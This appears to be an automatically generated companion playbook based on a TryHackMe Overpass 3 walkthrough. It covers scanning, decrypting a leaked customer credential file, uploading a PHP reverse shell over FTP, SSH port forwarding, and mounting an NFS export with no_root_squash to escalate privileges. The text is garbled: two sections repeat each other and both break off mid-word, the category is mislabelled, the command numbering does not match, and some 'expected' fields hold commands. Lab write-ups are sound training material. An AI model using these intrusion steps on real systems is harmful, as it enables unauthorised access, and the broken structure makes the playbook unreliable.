# Overpass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D7F12287E628DCEE`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Overpass.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Overpass.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This is write-up for tryhackme room name overpass3 Difficulty Level - Medium Start with Nmap scan as usual. FTP won't allow anonymous login so we need to enumerate further. Run gobuster In backups directory we can find ZIP file, when unzip the file we able to find GPG encrypt Excel file and key. first need to import the gpg key, then we can decrypt open the file we get some customer details with passwords we have couple of username and password, when we try to those credential for SSH login it fail, but FTP login for Paradox user works. The backups directory look similar to what we saw in browser. we can upload shell file and get reverse shell. To execute the file add this to URL. replace your shell name with "php-reverse-shell.php" got shell successfully, we know paradox password worked in FTP so he might used same password for user login try to change user. User flag in james home so w

## Concept

This is write-up for tryhackme room name overpass3 Difficulty Level - Medium Start with Nmap scan as usual. FTP won't allow anonymous login so we need to enumerate further. Run gobuster In backups directory we can find ZIP file, when unzip the file we able to find GPG encrypt Excel file and key. first need to import the gpg key, then we can decrypt open the file we get some customer details with passwords we have couple of username and password, when we try to those credential for SSH login it fail, but FTP login for Paradox user works. The backups directory look similar to what we saw in browser. we can upload shell file and get reverse shell. To execute the file add this to URL. replace your shell name with "php-reverse-shell.php" got shell successfully, we know paradox password worked in FTP so he might used same password for user login try to change user. User flag in james home so w

## Objective

Reproduce the documented solution for Overpass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, gobuster, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -A -oN initial $IP
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** $ gpg --import priv.key

$ gpg CustomerDetails.xlsx.gpg

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** http://$IP/backups/../php-reverse-shell.php

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
#no root squash for NFS
/home/james *(rw,fsid=0,sync,no_root_squash,insecure)

#ssh public key
id_rsa.pub 

#local listen open port
program vers proto   port  service
    100000    4   tcp    111  portmapper
    100000    3   tcp    111  portmapper
    100000    2   tcp    111  portmapper
    100000    4   udp    111  portmapper
    100000    3   udp    111  portmapper
    100000    2   udp    111  portmapper
    100005    1   udp  20048  mountd
    100005    1   tcp  20048  mountd
    100005    2   udp  20048  mountd
    100005    2   tcp  20048  mountd
    100005    3   udp  20048  mountd
    100005    3   tcp  20048  mountd
    100024    1   udp  42167  status
    100024    1   tcp  34731  status
    100003    3   tcp   2049  nfs
    100003    4   tcp   2049  nfs
    100227    3   tcp   2049  nfs_acl
    100021    1   udp  41637  nlockmgr
    100021    3   udp  41637  nlockmgr
    100021    4   udp  41637  nlockmgr
    100021    1   tcp  33285  nlockmgr
    100021    3   tcp  33285  nlockmgr
    100021    4   tcp  33285  nlockmgr

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
sudo ssh -L 111:127.0.0.1:111 -L 2049:127.0.0.1:2049 -L 20048:127.0.0.1:20048 -i id_rsa paradox@IP
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** sudo mount -t nfs -o nolock localhost:/home/james /tmp/mount

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Overpass.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Overpass.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
